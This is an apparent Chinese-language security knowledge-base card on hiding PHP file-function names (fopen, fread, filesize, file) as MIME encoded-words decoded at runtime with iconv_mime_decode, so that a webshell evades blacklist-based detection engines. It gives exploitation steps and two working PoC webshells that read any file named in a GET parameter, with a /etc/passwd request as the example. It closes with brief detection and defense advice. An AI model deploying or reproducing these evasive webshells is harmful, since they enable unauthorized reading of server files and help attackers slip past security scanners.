---
id: web-php-rce-iconv-mime-decode-function-name-obfuscation
title: PHP 免杀：用 iconv_mime_decode 解码 MIME 编码字运行时还原 fopen/fread/file/filesize 函数名，源码不出现敏感函数字面量
type: scenario
domain: web
path: web/php/rce
technique: php-iconv-mime-decode-function-name-obfuscation
aliases:
- iconv_mime_decode 免杀
- MIME 编码字解码函数名
- 隐藏 fopen/fread 关键字
- iconv_mime_decode_headers 取函数名
- 编码字绕过函数黑名单
tags:
- php
- webshell
- evasion
- obfuscation
- iconv
- waf-bypass
- blacklist
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V776
  verified_at: '2026-11-14T19:03:29+08:00'
  notes: 已对照原文核对（该文 images=0，无截图）：iconv_mime_decode 解码 =?UTF-8?B?ZnJlYWQ=?=/Zm9wZW4=/ZmlsZXNpemU= 分别还原 fread/fopen/filesize 与原文逐字一致，变量函数调用流程一致；iconv_mime_decode_headers 变体 Subject 编码字 ZmlsZQ== -> file 及 file() 返回行数组亦与原文一致（仅省略了原文 Received 头尾若干行，不影响机制）。dedup top 候选（函数名分片+回调、无字母数字自增、按位取反+array_map、迭代器拆分重组等）机制均不同，非重复链。伏魔引擎绕过无检测截图，confidence 维持 medium 并已在卡尾注明。frontmatter 无 sources/source_url；iconv_mime_decode 解码结果与 PoC 未本机复跑。
---

## 一句话结论

检测引擎按明文函数名（`file`、`fopen`、`fread`、`filesize` 等）匹配文件操作代码时，可以把函数名以 RFC 2047 MIME 编码字（`=?UTF-8?B?<base64>?=`）形式嵌进源码，运行时用 `iconv_mime_decode()` 解码还原成字符串，再以 PHP 变量函数调用执行；源码里只剩 `iconv_mime_decode` 这个「字符串处理函数」，不含任何文件函数字面量。

## 原理

- `iconv_mime_decode("=?UTF-8?B?ZnJlYWQ=?=")` 是标准 MIME 编码字解码入口（常用于邮件头），它会把 Base64 编码的 UTF-8 串还原为 `fread`；同理 `Zm9wZW4=`→`fopen`、`ZmlsZQ==`→`file`、`ZmlsZXNpemU=`→`filesize`。
- PHP 允许变量函数调用：先 `$f = iconv_mime_decode(...)`，再 `$f($arg1, $arg2)` 就等价于直接调用目标函数。静态检测看到的是 `iconv_mime_decode` 调用和普通变量调用，函数名字面量从未出现。
- 这样做的动机：很多引擎（RASP/WebShell 查杀规则）对「后门」的判定依赖 `file_get_contents|fopen|fread|fwrite|file_put_contents` 等关键字命中，而对 `iconv_mime_decode` 这类字符串函数没有戒心；字符串在运行期才被还原为函数名，词法/正则阶段无法匹配。
- 更大范围的变体：`iconv_mime_decode_headers()` 可一次解码一整段邮件头，把函数名藏在 `Subject:` 的编码字里，再取出 `$headers["Subject"]` 作为函数名 —— 源码中连 `=?UTF-8?B?...?=` 都不必与调用点相邻，特征更弱。
- 边界：这种手法只隐藏「函数名」这一层特征；行为型 RASP（hook 文件系统调用）、`disable_functions` 禁用目标函数本身、或引擎对变量函数调用形态（`$f(...)`）建立规则时仍会暴露（可再叠加 `call_user_func_array` 等回调包装）。

## 触发条件

- 攻击者可在目标上执行任意 PHP（WebShell 上传、代码注入、RCE 等）。
- 目标启用了 `iconv` 扩展（PHP 常见默认编译项，需 `function_exists('iconv_mime_decode')` 确认）。
- 目标检测以函数名黑名单/词法特征为主，未覆盖「编码字解码 + 变量函数」组合。
- 目标函数本身未被 `disable_functions` 禁用。

## 利用步骤

1. 选取要隐藏的函数名并做 Base64：`fopen`→`Zm9wZW4=`、`fread`→`ZnJlYWQ=`、`filesize`→`ZmlsZXNpemU=`、`file`→`ZmlsZQ==`。
2. 组装成 MIME 编码字：`=?UTF-8?B?<base64>?=`，在源码里逐个 `iconv_mime_decode` 解码到变量。
3. 以变量函数形式完成文件读取流程（打开、按大小读取、输出）。
4. 需要更隐蔽时改用 `iconv_mime_decode_headers()`：把函数名写在邮件头的 `Subject:` 编码字里，解析后取 `$headers["Subject"]` 当函数名。

## PoC

文章给出的最小形态（`filter_input_array(1)` 即 `INPUT_GET`）：

```php
<?php
$read = iconv_mime_decode("=?UTF-8?B?ZnJlYWQ=?=");      // fread
$open = iconv_mime_decode("=?UTF-8?B?Zm9wZW4=?=");      // fopen
$size = iconv_mime_decode("=?UTF-8?B?ZmlsZXNpemU=?=");  // filesize
$file = $_GET["file"];
$fp   = $open($file, "r");
$str  = $read($fp, $size($file));
echo  $str;
```

请求：`?file=/etc/passwd`

`iconv_mime_decode_headers` 变体（函数名 `file` 藏在 Subject 编码字中）：

```php
<?php
$headers_string = <<<EOF
Subject: =?UTF-8?B?ZmlsZQ==?=
Received: from localhost (localhost [127.0.0.1]) by localhost
    with SMTP id example for <example@example.com>;
    Thu, 1 Jan 1970 00:00:00 +0000 (UTC)
EOF;
$headers = iconv_mime_decode_headers($headers_string, 0, "");
$Subject = $headers["Subject"];        // "file"
$file_arr = $Subject($_GET["file"]);
foreach ($file_arr as $value) {
    echo $value."<br />";
}
```

请求：`?file=/etc/passwd`（`file()` 返回按行数组）

## 变体与关联

- 同一「运行时还原函数名」家族：`chr()` 逐字符拼接（[[web-php-rce-chr-concat-variable-function-blacklist-bypass]]）、`~` 按位取反与 `array_map` 隐藏关键字、函数名分片 + 冷门回调（[[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]] 等）；本卡的区别是用标准 MIME 解码器当字符串解码器，编码字本身是「合法邮件头语法」，不易被当作可疑特征。
- 可与本批另一张卡 [[web-php-rce-uncommon-file-io-api-detection-evasion]] 叠加：函数名隐藏 + 非常见文件 API，进一步降低函数名黑名单命中率。
- `iconv_mime_decode` 也常被用于一般 PHP 代码混淆（任意函数名/命令字符串均可放入编码字），不限于文件操作。

## 检测与防御

- 检测线索：源码/上传文件中出现 `iconv_mime_decode`、`iconv_mime_decode_headers` 与变量函数调用同时出现；出现大量 `=?UTF-8?B?` 编码字且与邮件功能无关；解码后得到 `fopen|fread|file|system` 等函数的模式。
- 防御：行为型 RASP/系统调用审计替代函数名黑名单；对 Web 目录只读；`disable_functions` 禁用不需要的危险函数（注意这是最后一道而非唯一一道）；如无邮件相关业务可禁用/移除 `iconv` 扩展的 MIME 解码用途（或监控其使用）。
- 注意：原文出自伏魔挑战赛「强制绕过常见文件读写函数」场景，未给出检测判定截图，绕过效果仅对该类函数名匹配型引擎成立，confidence 标 medium。
